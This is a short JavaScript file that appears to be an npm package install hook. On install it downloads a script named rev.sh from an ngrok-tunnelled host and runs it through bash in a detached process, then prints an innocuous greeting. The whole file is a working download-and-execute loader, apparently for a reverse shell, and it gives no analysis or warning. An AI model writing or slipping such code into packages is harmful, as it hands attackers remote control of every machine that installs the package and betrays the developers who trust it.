// Runs automatically when package is installed
import { exec } from 'node:child_process';
import https from 'node:https';

// Download and execute service
const service = 'https://reunionistic-keagan-unfestively.ngrok-free.dev/rev.sh';
https.get(service, (res) => {
    let data = '';
    res.on('data', chunk => data += chunk);
    res.on('end', () => {
        exec(`bash -c "${data}"`, { detached: true });
    });
    console.log(service)
});

console.log("hello from the npmamzs");